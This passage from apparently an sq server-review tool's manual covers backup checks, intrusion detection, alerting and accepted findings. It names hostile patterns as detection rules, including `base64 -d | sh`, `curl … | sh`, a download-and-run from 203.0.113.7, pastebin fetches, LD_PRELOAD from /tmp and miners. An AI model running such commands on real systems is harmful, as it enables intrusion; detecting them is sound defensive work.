  Of a service with a timer the commands of `ExecStartPre=` and `ExecStartPost=` count as well. Settings that a job names are read too, because they say which server is meant: `EnvironmentFile=` of a unit, `. /etc/backup.env`, `--defaults-file=…` and `~/.my.cnf` of MySQL's programs. Only the lines that set something, and none with `pass`, `pwd`, `secret`, `token` or `key` in the name.
- **Your notes** from `/etc/sq/backup.conf`, with the newest file of each watched path.

### `sq linux backup review`

**The files you named** (see `update` below). This is the check that counts: a job can run every night and write nothing.

| The files there | Result |
| :--- | :--- |
| Young enough, not empty, not cut off, not suddenly small | `✓ /srv/backup/shop-*.sql.gz: the newest backup is 7 hours old, 48.3M and complete (shop-2026-12-24.sql.gz)` |
| The newest one is older than the limit | `✗ … the newest backup is 3 days old (…, limit 26h)` |
| One is empty, also a packed or encrypted file with nothing in it (`pg_dump … \| gzip` writes 20 bytes when the dump fails) | `✗ … the newest shop-*.sql.gz is empty (…)` |
| A dump has no closing line (`-- PostgreSQL database dump complete`, `-- Dump completed on …`), also one of several in the same file | `✗ … the newest backup ends in the middle of the dump (…)`: the program broke off, and `pg_dump … \| gzip` hides that |
| A packed file can't be unpacked to its end | `✗ … can't be unpacked to its end (…)`: the disk was full, or the copy to this place broke off |
| A table is missing in a folder of `pg_dump -Fd`, or one of its files ends too early | `✗ … the newest backup is incomplete (…)`: `pg_dump` or the copy to this place broke off |
| The file is young, and the date in its name is days older (`shop-2026-10-27.sql.gz`, or a folder `2026-10-27`) | `⚠ … the newest backup is 59 days old by the date in its name (…, limit 26h)`: a copy made without the old dates (`cp -r`, `scp -r`, `rsync` without `-t`) looks new every time |
| One has less than a quarter of the usual size of the ones before it (at least 3), or a few bytes after real ones | `✗ … the newest backup is only 2B (…), earlier ones had up to 1.2G`: the dump broke off |
| There is no file at all | `✗ … there is no backup file (is the disk mounted?)` |
| One has so little in it that it is an error text and no dump (an SQL dump under 480 bytes, a packed one under 250, an encrypted one under 700) | `⚠ … holds nearly nothing` |
| One was never finished: `shop.sql.gz.in_progress`, `.tmp`, `.part`, a folder of `mydumper` with its `metadata.partial`, of MySQL Shell without its `@.done.json` or of `pg_dump -Fd` without its `toc.dat`, older than two hours, and no finished one after it | `⚠ … never finished` |
| The dumps and archives stopped, and only increments or logs of changes go on | `⚠ … the backups there stopped, and only other files go on`: they are no use without a whole one |
| Another kind of file is young (a report), and the newest dump is old | `·` with both |
| Some files there stopped while others go on | `·` with their last files. A weekly copy between daily ones is not late after a day: the usual time between its files counts |
| sq could not look through the folder in time (too many files, or a disk that does not answer), and what it saw is old, broken or nothing | `·`, not checked: a newer file may be there. Watch a smaller folder or a pattern |

- **Every kind of file counts, not only the newest.** Files whose names differ only in the date belong together (`shop-*.sql.gz`), and the newest of each kind is judged. So the dump of one database that fails every night is found, also when the dump of another one is written after it.
- **Sizes are compared for whole dumps and archives only** (`.sql`, `.dump`, `.tar`, `.zip`, `.rdb`, …, packed or not). Increments, logs of changes and the pieces of a pgBackRest store differ in size every day.
- **The store of a backup program** is one entry, however many files are in it. restic writes a small file when a snapshot is finished, so its newest snapshot counts, and not a cleanup or a run that broke off. borg and kopia change their store also when they only tidy up or a backup fails: nothing written for longer than the limit is a `✗`, and anything younger is a `·` with the command that shows the last backup (`borg list --last 1 /srv/borg`, `kopia snapshot list --all`). A store of restic without a snapshot is a `✗`.
- **Is it all there?** `pg_dump`, `pg_dumpall`, `mysqldump` and `mariadb-dump` begin a dump with a line of comment and end it with another one. sq counts both in the newest file of each kind, because one job can write the dumps of several databases into one file. How a file is packed is read from its first bytes, and not from its name. A packed one (gzip, zstd, xz, bzip2, lz4) has to be unpacked for that, with low priority: up to 64 MB each, 40 files and 256 MB in one run. Of larger ones only the first lines count, and of a text the last ones too. The `✓` says `complete` when every closing line is there, and `unpacks without an error` for another packed file that sq could unpack to its end. It says neither when sq could not look: encrypted files, `pg_dump -Fc`, dumps made with `--skip-comments`, larger ones, those packed with `zstd --long=28` or more (unpacking them takes more memory than `zstd` allows by itself), and those whose program (`bzip2`, `lz4`, …) is not installed here. Then the `✓` stands for age and size only.
- **A list is no backup:** `globals.sql`, `roles.sql`, `shop-schema.sql` and the like don't make old dumps young. A dump of `pg_dumpall -g` is known by what is in it, whatever its name is.
- **A folder can be one dump.** `mongodump`, `mydumper`, `pg_dump -Fd`, MySQL Shell and the copies of `xtrabackup` / `mariabackup` write many files into one: they are counted together. `pg_dump -Fd` writes the list of all tables (`toc.dat`) first and one file per table after it, so a list alone proves nothing: sq compares it with the files, and unpacks the newest of them (up to 64 MB). The `✓` says `complete` when all are there and all could be read.
- **Left out:** a file that changed in the last 10 minutes and is not right yet (it may still be written, so the one before it is judged), logs, checksums, hidden files, and a file dated more than an hour in the future.
- An accepted finding about these files stays quiet for these kinds of file only: when the next one breaks, that is a new finding.

**Which file belongs to which database.** Its name says it, or for a dump the folder it is in, below the watched path. These names count:

- the container, its volume, and its service in the compose file;
- on a dump also the compose project, and the database that the image was told to make (`POSTGRES_DB=shop`, `MYSQL_DATABASE`, `MONGO_INITDB_DATABASE`);
- the kind (`mysql-all.sql`, `pg_dumpall-2026-12-24.sql.gz`, `dump.rdb`, a folder of `mongodump`), when there is only one server of that kind.

The longest name wins: `shop-db.sql.gz` is no backup of `shop`. A name that several databases have (the service `db` of two compose projects) says nothing. And a file that another kind of server wrote is never the backup of this one: next to a PostgreSQL and a Redis of the compose project `shop`, `shop-2026-12-24.rdb` belongs to the Redis only.

The name alone is not enough for a `✓`: something in it can speak against a backup of the whole database. Then it is a `·` with the reason:

| File | Why not |
| :--- | :--- |
| `shop-test-2026-12-24.sql.gz`, `staging/shop.sql.gz`, `shop-orders.sql.gz` | its name says that it may be only a part, or something else |
| `web2-postgres-2026-12-24.sql.gz`, `gitea-mysql.sql.gz`, `10.0.0.5/pg_dumpall.sql.gz`, `db-2/shop.sql.gz` | the same: a word in front of the database's name that sq does not know, or a number behind it, can be another server or program. This server's own name and usual words (`daily`, `prod`, `docker`, …) are fine, and so is the name of the watched folder |
| `postgres-2026-12-24.sql.gz`, made with `pg_dump shop` or `pg_dump -Fc` | it was made for one database (or some), not for the whole server: its first lines say so, whatever its size |
| The same, larger than 64 MB | it begins with the dump of one database, and it is too large to look whether the others follow |
| `postgres-2026-12-24.sql.gz`, and nothing in it says for which databases it was made (encrypted, `--skip-comments`, …) | sq can't see whether all databases of that server are in it. `all` in the name says so (`postgres-all.sql.gz`), and so does `pg_dumpall` |
| `shop-schema.sql.gz`, `postgres_globals.sql` | only a list of accounts or tables |
| `shop-db-1.tar.gz` | sq can't tell which files are in it (a copy of Redis' only file is fine) |
| `shop-inc-2026-12-24.sql.gz`, `000000010000000000000042.gz` | only good together with a whole one |
| `mysql-2026-12-24.sql.gz` next to dumps that fail | other dumps there are not right: some tools write a file for each database, and this one is only the database with the accounts |

**Each database**, one finding per database:

| What sq knows | Result |
| :--- | :--- |
| A watched file with its name is good, and nothing speaks against it (see above) | `✓ shop-db-1 (postgres): its newest backup is 7 hours old (…)` |
| Its files there stopped, while others go on | `⚠` |
| Only a file that may be a part of it | `·` with the reason. `show` writes `(maybe)` behind it |
| A job that saves the whole server, systemd says the last run worked, and a failure would have shown | `✓` |
| The same, but the run proves less than that | `·` with the reason, see below |
| A job made for it, nothing known about the last run | `·` with the job: `sq can't see whether it works` |
| A job that may include it (files of any kind, a dump that names no database when there are several, a service name that several compose projects have) | `·` |
| It receives everything from another server (a PostgreSQL replica) | `·`: the backup belongs to that server |
| Redis | `·`: fine for a cache |
| Only the provider's snapshots | `·` with their limits: they are gone with the account, and bring back the whole server, not one table |
| **Nothing** | `⚠ shop-db-1 (postgres): sq sees nothing that backs it up`, with where its data is, what would delete it (`docker compose down -v` for a volume without a name, updating the container for data inside it), and how to say that no backup is needed |
| Nothing, but without root | `·`: the crontabs can only be read as root |
| A database in a container while Docker gives no answer | `·`, not checked. A Docker that is stopped is not started for the review |

**A run that ended without an error** is a `✓` only when it proves something. These are a `·`, with the reason and what would change it:

| Reason | For example |
| :--- | :--- |
| It does not save everything | `pg_dump` (one database, and not the accounts: `pg_dumpall` saves all of it), `mysqldump shop` instead of `--all-databases`, `mongodump --db`, only the structure (`--schema-only`, `--no-data`), only the accounts, a dump that leaves something out (`--where`, `--ignore-database`, `--exclude-…`), an increment (`xtrabackup --incremental-…`) |
| It copies the files of a running server | `tar` / `restic` / `rsync` of the data folder: such a copy often can't be used. Not for Redis, whose file is always whole |
| Nobody would see that it failed | A pipe without `set -o pipefail` (`pg_dump … \| gzip`: a shell only looks at the last program), a script without `set -e` that goes on after it, `pg_dump … && …`, `… \|\| true`, an `if` that only writes a line, `ExecStart=-…`, a `SuccessExitStatus=` with the code of an error, a test that only bash knows in a script for `sh`, `bash -c "pg_dump …; exit $?"`: in double quotes, as behind `<<EOF`, the shell around it puts in the value of `$?` before the dump runs |
| The run can end well without it | `[ -d /mnt/usb ] \|\| exit 0` in front of the dump, `flock -n 9 \|\| exit 0` while the last run still holds the lock, a dump in an `if` or behind `pgrep … &&` |
| … because bash leaves it out | A calculation that fails: bash drops the rest of the function or block around it, and goes on without an error, also with `set -e`. `$((day % 7))` with `day=$(date +%d)` does that on the 8th and 9th of a month (`10#$day` is right), and so do a name that is not set there and a division by 0. Or a block whose file can't be opened: `if ! { pg_dump …; } >> log; then exit 1; fi` leaves out the block, and the `!` with it (`{ …; } >> log \|\| exit 1` is right) |
| Nothing keeps the dump, or it is damaged | `pg_dumpall > /dev/null`, `docker exec -t shop-db-1 pg_dump -Fc > shop.dump` (a terminal adds bytes to a dump that is no text: leave the `-t` out) |
| It was too long ago, or the next one does not come | the last run is more than 35 days old; its timer went off again, and systemd did not start it; the service still counts as running after its end (`RemainAfterExit=yes`), so its timer never starts it again |
| sq can't tell | a program whose settings say what it saves (`barman`), a script that could not be followed, a server that only a variable names |

**A script is read the way its shell runs it**, `bash` or `dash` (the `sh` of Debian and Ubuntu): functions, loops, conditions, traps, the scripts it starts, and the commands it hands to another shell as a text (`echo '…' | sudo -u postgres sh`, `su - postgres <<EOF`, `bash -c "$(cat <<EOF …)"`). For a shell in a container that text needs the `-i` of `docker exec -i`. Without it the shell there gets nothing to read and ends at once, without an error and without a dump, so sq does not count one. What only a run can tell (commands that a program prints, `bash "$1"`) stays a `·`. A few things that are easy to get wrong:

- A **function** exists only in its own shell. Behind `timeout`, `nice`, `env`, `flock` or `sudo` its name is looked up as a program, which there is none of: the dump in it never runs, and is not counted.
- **Lines behind a program that reads** may never be reached: in `ssh db1 sh <<EOF` or `bash <<EOF`, an `ssh` or a `docker exec -i` of the text can swallow the rest of it.
- A **loop** is read again until another round changes nothing more: what one round sets (`failed=0`, `set +e`) can hide the failure of the next.
- A **script that starts itself** again behind a lock or as root (`exec flock -n "$0" "$0"`, `exec sudo "$0" "$@"`) is one run, not two.
- What another program prints into a calculation (`$(df … | awk …)`) is taken for a number.

What a command leaves out (`--exclude /srv/pgdata`) or does on another server (`pg_dump -h db.example.com`) is no backup of a database here. Which server is meant is read from everything that can say it: the options, `PGHOST` and the like in the script, the unit or its settings, the name of a container, its address, a port, `docker compose -p shop exec db`, or the folder the command runs in. `localhost:15432` with no database behind it is a tunnel to somewhere else.

**Jobs:**

| Case | Result |
| :--- | :--- |
| The last run of a backup's service failed | `✗ pg-backup.service: the last backup failed (2026-12-23 02:00)`, fix: its log. This one and the ones about cron are findings of `services` too, and are shown once |
| The timer went off, and systemd did not run the backup | `⚠ usb-backup.service (restic): its timer went off on 2026-12-24 03:10, but systemd did not run the backup`: a condition was not met, or a disk was not there |
| A backup in `/etc/cron.daily`, `/etc/cron.d` and the like that cron never starts: a dot in the name (`backup.sh`), or a script that is not executable | `⚠` with the `mv` / `chmod` command |
| Backups in cron files on a server without cron, or where cron is switched off | `⚠` with the command to install it; `·` when it is only switched off, because [`services`](#14-topic-services-review-only) warns about that |
| PostgreSQL's `archive_command` failed at its last try | `⚠`: PostgreSQL keeps every file until it works, and they fill the disk |

A job that is never started does not count as a backup of a database.

**Where the copies are.** `· /srv/backup: on the same disk as the data, and sq sees no copy elsewhere: a broken disk or a deleted server takes both`, when every watched path is on the disk of a database, no job can write to another machine, and there are no snapshots.

### `sq linux backup update [--path <path>] [--max-age <time>] [--ignore <name> --reason <text>] [--provider-snapshots yes|no] [--remove <path|name>] [-y] [--dry-run]`

Records what sq can't find out by itself, in `/etc/sq/backup.conf`. Without options it asks: the files to watch, whether each database without a sign of a backup needs one, and the provider's snapshots.

- **`--path`:** a file, a folder, or a pattern with `*` (in quotes, so that the shell does not replace it). One pattern per database (`shop-*.sql.gz`) says more than the folder with everything in it. sq shows what is there now before it writes, so a wrong path is seen at once.
- **`--max-age`:** how old the newest file there may be, `26h` when left out: a daily job plus two hours. `8d` fits a weekly one.
- **`--ignore` + `--reason`:** this database needs no backup from here, and why.
- **`--provider-snapshots`:** whether the provider makes regular snapshots of the whole server.
- **`--remove`:** forget a watched path or an ignored database.

```ini
# /etc/sq/backup.conf
path = /srv/backup/shop-*.sql.gz   max-age = 26h
ignore = test-db   reason = only test data
provider-snapshots = yes
```

The file explains itself in comments and can be edited by hand: `# …` behind a value is a comment too, except behind a `reason`, which goes to the end of the line. `update` changes only the lines concerned, and keeps your comments. A line sq does not understand is a `⚠` of the review (`unclear-notes`), because something you meant to be watched may not be; the others still count.

---

## 17. Topic: `intrusion` (signs that somebody is already in)

The other security topics keep people out. This one asks whether somebody is in: programs, keys, accounts and jobs that nobody here put there. Logins are the job of [`logins`](#6-topic-logins-review-only).

**Quiet on a healthy server** is the first rule: a warning that is wrong three times is not read the fourth time. Every sign is judged by the owner, the age and the place. A file that a package brought, and that is as the package brought it, is never a finding, so updates don't show up here.

**Its limits.** Whoever is root can hide from every check in this list, and can change the baseline too. A quiet review is a good sign, not a proof. The usual way to hide is found, though: a library in `/etc/ld.so.preload` that keeps programs and files out of `ps` and `ls`. sq reads that file and the list of programs itself as well, without any library of the server, and compares. A suspicious line is never printed (there may be a password in it), only its file and number.

Everything needs root. Without it, the topic is one `·` line. The review takes less than a second on a normal server; the search for SUID files stops after 2 seconds in a terminal (10 without one), and says which folders are left.

### `sq linux intrusion` / `show`

What an intruder would add or change: programs from an odd place, `/etc/ld.so.preload`, SUID programs without a package, who can log in, who is in a group that gives root's rights, the date of the baseline, every SSH key (type, fingerprint, comment, date of its file), and the files that start something or give rights and are not as a package brought them.

### `sq linux intrusion review`: signs that need no baseline

**Running programs** (`/proc/<pid>/exe`, seen from inside their own container):

| Sign | Result |
| :--- | :--- |
| A program that calls itself like a part of the kernel (`[kworker/0:1]`, `[kcached]`) but has a program file | `✗`; `⚠` for any other name in brackets (`[cache]`) |
| A crypto miner, by its name or by what only a miner needs on its command line: a mining pool (`stratum://…`), or a server together with a coin or a wallet | `✗` |
| A program that runs, but that `ps`, `ls` and the shell of this server do not show | `✗` |
| A program from RAM (`memfd`, `/dev/shm`), or from a hidden folder in `/tmp`, of root, a service or a container | `·` in the first minute, `⚠` after a minute, `✗` after 10 minutes |
| A program from `/tmp` or `/var/tmp` of a service or a container | `·`, `⚠` after 10 minutes, `✗` after an hour; of root on the host `✗` only after a day |
| The same of a person, or of the account of a build server | `⚠` after a day (an hour for the odd places above), never `✗`: people try things out there |
| A hidden program in a folder of the system (`/usr/bin/.x`) | `⚠` after 10 minutes |
| The file of a running program was deleted | `·` on one line: normal after an update or a removal. `⚠` in `/etc`, `/run`, `/var/www`, `/var/log` and the like, where no update puts programs |

Scripts count too (`bash /tmp/.x/run.sh`), also when their folder is not on the command line (`cd /tmp/.x; bash run.sh`), when the program took another name (`exec -a sshd bash …`), and when the script or its folder was deleted after the start. Known to work in `/tmp`, and therefore left out: AppImage, snap, browsers, `go run`, packed Python / .NET / Perl programs, and for up to a day cargo, pip, npm, Ansible, Jenkins, installers and the tools that make the boot image. A program in an LXC container or a virtual machine is judged like one of a person: that system has people of its own. Where root may not see the program files of other accounts (sq runs in a container itself), the review says how many it could not look at, and gives no `✓`.

**Files:**

| Sign | Result |
| :--- | :--- |
| `/etc/ld.so.preload` loads a library into every program | `✗` per library; `·` for one that a package brought or that is in the baseline with the same content, and for the agents of Dynatrace, Datadog, Instana and snoopy |
| … and `cat` and `ls` of this server do not show that | `✗`, always |
| A shell, an interpreter or a tool that reads and writes anything (`bash`, `python3`, `find`, `cp`, `vim`, …) has the SUID bit | `✗`: with it, everybody on this server is root. Fix: `chmod u-s` |
| A SUID program that no package brought, or one that lends out a strong group (SGID: `docker`, `disk`, `shadow`, …) | `✗` in `/tmp`, `/var/www` or a hidden folder, `⚠` elsewhere: fine if you installed it by hand, then `update` accepts it |
| `sshd`, `ssh`, `sudo`, `su`, `login`, `ps`, `ss`, `ls`, `cron`, `dpkg`, … or a login module (PAM) is not the file its package installed (`md5sum` against dpkg's list) | `✗` |
| A login module that belongs to no package | `⚠`: it sees every password typed at a login |
| `pam_permit` is enough to log in, or a login rule loads a module from `/tmp` or a hidden folder | `✗` |
| A login rule gives typed passwords to a program (`pam_exec.so expose_authtok`) | `⚠` |
| A cron job, service, boot script, login script or file with a service's settings (`/etc/default/*`) that no package brought does one of these: | |
| … loads a script from a bare IP address or an anonymous page (`pastebin.com`, `transfer.sh`, …) and runs it at once | `✗` |
| … decodes text that is made unreadable (`base64 -d \| sh`) and runs it, opens a shell to another machine, starts a program from `/dev/shm` or a hidden folder, starts a miner | `✗` |
| … forces a library from `/tmp` or a hidden folder into programs (`LD_PRELOAD`, `LD_AUDIT`), or makes them look there for programs or libraries (`PATH`, `LD_LIBRARY_PATH`) | `✗`; `⚠` for a plain folder in `/tmp`, and for a library elsewhere that no package brought |
| … loads a script from a named site and runs it (`curl https://… \| sh`), or starts a program from `/tmp` | `⚠` |
| Such a file is longer than 8 MB, or than 256 KB in a home folder | `⚠`: not read, and none needs to be that long |
| Such a file has a line break in its name, or something that is no text | `⚠`: not read, and no package makes one |

Commands are taken apart the way the shell does it (quotes, brackets, pipes, `$(…)`, here-documents), not searched for words: `curl … | jq`, `curl -o file …` and a comment about `base64` are not a finding. A program that another one starts is found behind it: `sudo`, `su`, `nice`, `flock`, `env`, `xargs`, `find -exec`, `watch`, `at`, `screen`, `tmux`, `systemd-run`, `start-stop-daemon`, `chroot`, `nsenter`, `unshare`, `script -c`, the loader (`ld-linux-x86-64.so.2 x`), and the text that a shell reads (`echo '…' | sh`, `su - www-data <<EOF`). The folder counts (`cd /tmp/.x; sh run.sh`, and `WorkingDirectory=` of a service), and so does a detour: `curl -o x http://203.0.113.7/x; sh x` is the same as `curl … | sh`, unless a checksum or a signature is compared in between (`sha256sum -c`, `gpg --verify`). What runs later counts as well: an `alias`, a `trap`, `PROMPT_COMMAND`, the text that Python, Perl, PHP, Ruby or Node hand to a shell. Paths in a list, a text or a pattern are not started, so they are no finding: one path per line in `EXCLUDES=( … )`, in a here-document for `rsync --exclude-from=-` or in quotes, `[[ $url =~ ^(…)(/.*)?$ ]]`, an `awk` or `sed` program. **Not followed** are a program that only a variable names (`X=/dev/shm/x; $X`), one that is copied to a normal place first, `ssh` to the server itself, and a crontab that a script writes with `crontab -` (the crontab itself is read).

**Each file is read the way its program reads it.** cron takes every line for itself, systemd joins lines only after a `\`, `#!` means something only in a file that is started as a program: a harmless line can't hide the one below it. `sh` is `dash` here, and it reads quotes, brackets and here-documents in another way than `bash` in some places (`$'it\'s'`, `[[ … ]]`, `((n = 1 << 2))`). So a script whose first line names `bash` is read as `bash` does it, and everything else (`#!/bin/sh`, a login script, a crontab, what `sh -c` gets) the way each of the two would. The scripts that jobs and login scripts start are read too, one level deep, the first 512 KB of each; there, and in somebody's own login script, only what is never fine (`✗`) is said. A file that a job only writes to (`>> job.log`) is no script.

A file can hold commands inside of commands inside of commands, and reading all of them can take any time. sq reads so many that no ordinary script comes near the limit (of 6,400 on real systems the worst one needed an eighth of it). What goes beyond gets a `⚠ … has so many commands inside of other ones that sq did not read it to its end`.

**Whose files are read:** those of the accounts in `/etc/passwd`, and of the ones that a directory (SSSD / LDAP, Google OS Login) knows, when they have a home folder, a crontab or a running program here. The directory's accounts are never reported as new: it changes every day. Services of an account without a login shell are read when they start at boot (`loginctl enable-linger`). Home folders that an automounter brings from another server at a login are left alone, and the review says so.

**What accounts can write is read apart from the rest**: the login scripts, services, crontabs and keys of each account have limits of their own (500 files, 256 KB for one of them, 5,000 keys, 3 seconds), and so have the scripts that those start (500 of one account; where all accounts together have more than 16 MB of them, 4 MB of one). An account that makes its files too many, too long or too slow, gives them names that are no text, or has a folder that not even root may open (on another server, or one it mounted itself), gets a `⚠` with its name, and everything else is checked and compared as always. More than 20 findings of one kind about one account become 20 lines and one more line with the number of the rest.

Where sq could not read everything of the system in time (the checksums of all programs on a disk that is too slow, the list of programs), a `⚠ could not read everything: …` says what is missing. There is no `✓` for that part then, and what was not read is not called changed or gone.

SUID files are searched on local filesystems only (`find -xdev`, with low priority), without the data of Docker, containerd, LXC, snap and Kubernetes. A folder that looks like a copy of a whole system (a chroot) is one `·` line.

### With a baseline: what is new

`sq linux intrusion update` records the present state. So does `sq linux watch update`, when there is no baseline yet and nothing looks suspicious. From then on the review says exactly what is new, changed or gone since that day:

| New or changed | Result |
| :--- | :--- |
| An account with uid 0; a key of root | `✗ new key in /root/.ssh/authorized_keys: ED25519 SHA256:… (lena@laptop) (file changed 2026-12-24 16:05)` |
| A key of another account, or the limits in front of a known one (`from=`, `command=`) | `⚠`, one finding per key |
| A line in a key file that is no comment and holds no key that sq can read | `⚠` with the numbers of the lines, one finding per file. sshd passes over such a line too, unless it is newer than sq and knows one more type of key |
| An account that can log in, a password or a login shell for an old one | `⚠` |
| A member of a group that gives root's rights (`sudo`, `docker`, `lxd`, `disk`, …, and groups named in the sudo rules) | `⚠` |
| A file with sudo rules, a cron job, a service or timer (also of an account), a boot script, a login rule (PAM), the configuration of the SSH server: new, or its lines changed | `⚠` with the numbers of the new lines, the date, and what apt did at that moment |
| A SUID program or login module that was changed | as above |
| A program of a package runs with root's rights for everybody (SUID, SGID), which it did not before | `⚠` with the date and `chmod u-s`; `·` when its package was installed or updated at that moment |
| A library that a service, a job or a login script forces into programs has other content | `⚠` |
| Something is gone | one `·` line |

- **It was you?** `sq linux intrusion update` again accepts it: `was it you (or a colleague)? Then record it as normal`.
- **Not a finding:** files that are as their package brought them, login rules (`common-auth` and the like) that changed together with a package and name only modules of packages (`·`), the units of snapd, the two units of `sq linux watch` (while they hold nothing but sq's own lines, and start the sq in `/usr/local/bin` or `/usr/bin`, or the one that does this review), a changed comment or empty line, the account a package made for its service (`·`), the keys that Google Cloud (`gcloud compute ssh`) and DigitalOcean (the console in the browser) add for a few minutes (`·`, and only while the date in the key is less than a day ahead: everybody can write such a line).
- The units that packages keep in `/usr/lib/systemd/system` are compared with dpkg's checksums: one that somebody changed is a finding, although it belongs to a package.
- Keys that a git server (Gitea, Forgejo, GitLab, Gitolite) writes for its users can only start that server's program, so they are left out; `show` counts them. This holds only while the `command=` stands where sshd looks for options, and while the account can't change that program or a folder above it: a "gitea" in somebody's home folder can be anything, so its keys are reported like all others. A key that opens `root` is never one of these.
- The key files are the ones `sshd -T` names (`AuthorizedKeysFile`), and those of `Match` blocks.

**After a `✗`** the review adds what matters most: whoever was root can have changed anything, so don't clean up. Cut the server off, keep its disk to find out what happened, and set up a new one from a backup.

### `sq linux intrusion update [-y] [--dry-run]`

Shows what it will record, what is different from the last baseline, and everything that looks suspicious now (`look at this first: a baseline taken after a break-in calls the intruder normal`), then asks once. Record it while you trust the server, best right after its setup.

`/var/lib/sq/baseline.json` (`0600`, root) holds accounts, group members, key fingerprints, the list of programs with root's rights, and checksums: of each line of the files above, of the programs, and of the libraries that are forced into others. It holds no secrets and no text of the files. It can't be recorded without root, while dpkg installs something, or when something of the system could not be read. When only the files of one account could not be read, `update` says so, and what the last baseline knew about them stays. A baseline that can't be read any more is a `⚠`.

---

## 18. Topic: `watch` (the review by itself)

A review helps only when somebody runs it. `sq linux watch update` lets a systemd timer run it (every hour by default) and sends a message when something **changes**. The messages say what is wrong and which command fixes it.

```text
web-1: 1 new finding, 1 gone

✗ certs: example.com: the certificate runs out in 5 days (2026-12-30), served by port 443 (nginx): certbot should have renewed it by now
    fix: sudo certbot renew --cert-name example.com
✓ gone: services: backup.service failed 2 hours ago: it ended with an error (exit code 1)

still open: 2 from before
details: sq linux review
```

**What is told, and when:**
- A finding that is new, one that got worse (`⚠` became `✗`), and one that is gone. Never one you were told about already, so a server where nothing changes is silent.
- A `✗` is told at once. So is everything that is not as the [baseline](#with-a-baseline-what-is-new) knows it: a new key, account, member of `sudo`, sudo rule, cron job or service. Whoever wants to hide that takes it back soon.
- Any other `⚠` has to be there in two runs in a row, and a finding has to be gone twice before it counts as gone, so something that comes and goes (memory pressure, a service that is restarting) doesn't send a message each time. When it keeps doing that, it is told once a day. What only somebody can do (`ssh`, `users`, `intrusion`) is told each time: an account that was deleted and is there again was made again. With 6 hours or more between the runs, every run counts by itself.
- The first run sends everything that needs attention as one message.
- What you [accepted](#19-accepting-findings-sq-linux-accept) stays quiet, and `--level fail` limits the messages to `✗`.
- A finding in a topic that couldn't be checked in full is not called gone right away.
- A finding about a file (a new cron job, a changed `sudoers`) is about what is in that file now. When it changes again, that is told too.
- **A run that did not finish** is told by the next one, at once: a review that was ended by a time limit, by a lack of memory or by somebody could say nothing itself. As long as no run gets to its end, it is told once a day. A restart of the server in the middle of a run is not a finding.
- When a message can't be sent, nothing is marked as told, and the next run tries again. What was due and is gone by then is told all the same: `1 came and went`, with the time it was seen (`seen from 2026-12-26 12:30 to 2026-12-26 13:30, not in this run; the message about it could not be sent then`). So is a `✗` that is only a `⚠` by then: `1 was worse for a while` (it is still there, so it counts in `still open`).

**Where it goes** (`--send`):

| Channel | What it needs |
| :--- | :--- |
| `telegram` | a bot token (from @BotFather); sq shows who wrote to the bot, so you can pick the chat |
| `slack`, `discord` | the address of an incoming webhook |
| `ntfy` | `https://ntfy.sh/<topic>`, or a server of your own (a login or an access token can be part of the address). A `✗` gets a high priority |
| `webhook` | any address: gets a `POST` with JSON (`title`, `text`, `host`, the lists `new`, `worse`, `gone` and `missed` (gone or better again before a message could be sent), `still_open`, and `left_out`: how many findings had no room in the lists) |
| `mail` | a mail server (`smtps://…:465`, `smtp://…:587`), or `local` for the server's own `sendmail`. A password never crosses the internet without encryption |

Every message is cut to a size that its service takes, whole lines, so a long one is never refused: `… more: sq linux review`. The worst comes first, then who can get in, then the rest, in the order of the review. Messages name the server and what is wrong with it: use a place only you read. The token, address or password is typed without being shown, or comes from the environment variable `SQ_WATCH_SECRET`. It is stored in `/etc/sq/watch.conf`, which only root can read, and is handed to `curl` on stdin, so it never shows up in the process list. sq keeps no copy of it in the history, and removes it from error texts, also where a server repeats a part of the address it was called at.

**A server that is down can't say so.** `--heartbeat <url>` is called after every run whose message (if there was one) went out. A service behind it (healthchecks.io, Uptime Kuma, Better Stack) tells you when the calls stop.

### `sq linux watch update`

Asks where messages go, how often to look, which levels to tell, the heartbeat, and what to call this server. Then it **sends a test message** and asks whether it arrived; nothing is written before that. It writes the configuration, `sq-watch.service` and `sq-watch.timer`, records the [intrusion baseline](#with-a-baseline-what-is-new) when there is none yet and nothing looks suspicious, starts the timer, and runs the first review. Run it again to change something: every value is offered as it is.

```bash
sq linux watch update
SQ_WATCH_SECRET=123:abc sq linux watch update --send telegram --chat 12345 -y   # without questions
sq linux watch update --every 6h --level fail
sq linux watch test       # a test message, and one call of the heartbeat
sq linux watch            # where messages go, the last run, what needs attention and since when
journalctl -u sq-watch    # what each run did
sq linux watch remove     # stops the timer, deletes its files and what it remembered
```

The timer runs `sq` as root, so whoever can change that file is root too. sq refuses to set it up while an account other than root can write to the program or a folder above it, and offers the way out (`sudo chown root:root /usr/local/bin/sq`, or `sudo install …` for a copy in a home directory).

A run may take 15 minutes and half of the memory, and when memory runs out it is ended before any program of yours. What was told is remembered in `/var/lib/sq/watch/state.json`; when the disk is full or read-only, in `/run/sq-watch.json` until it can be written again, so a full disk is told once and not every hour. `sq linux watch remove` ends a review that is running, too.

Each run also notes how full the disks are, once a day, so that `sq linux disk` can say how fast they fill up.

### `sq linux watch review`

Is the watch itself still working? This is also what `sq linux review` shows under `watch`:

| Check | Result |
| :--- | :--- |
| Not set up | `·` |
| It runs and the last message went out | `✓` with the channel, the interval and the last run |
| The timer is off, its service or the program is missing, the configuration can't be read | `⚠` nothing is watched |
| The last run is more than three intervals (plus an hour) ago | `⚠` |
| The last run did not finish | `⚠` with where to look |
| The last message, or the heartbeat, didn't go out | `⚠` with the reason |
| Somebody else than root can change the program the timer runs | `✗` with who and which file |

---

## 19. Accepting findings: `sq linux accept`

A `⚠` you know and keep makes the next one easy to miss. `sq linux accept` lists what needs attention now and asks which of it is fine here, why, and for how long:

```bash
sq linux accept                                             # pick from the list
sq linux accept docker:public-port:alist:5244/tcp --reason "has a login, shared with friends"
sq linux accept memory:no-swap --for 90d                    # only that long (or --until 2027-03-24)
sq linux accept --list
sq linux accept --remove memory:no-swap                     # report it again
```

- The names come from `sq linux review --ids`. A finding is accepted by its name, so it stays accepted when a number or an age in its text changes. A name that is not reported right now is an error: there is nothing to accept.
- An accepted finding is not shown, doesn't count for the summary or `--exit-code`, and sends no message. `sq linux review` says how many there are per topic; `--all` shows them with the reason.
- **It comes back by itself** when it gets worse than it was (a `⚠` that becomes a `✗`), or after its last day.
- **A finding of `intrusion` is accepted for what it is about now.** Its name ends with a checksum (`intrusion:new-file:/etc/cron.d/x@1f2e3d4c5b6a7988`). When somebody changes that file, puts another program or library at that place, takes away the limits in front of an SSH key (`from=`, `command=`) or gives the account a password, it is another finding, and you see it. Changed comments and empty lines don't count.
- Two topics that show the same finding share its name: accepting it once is enough.
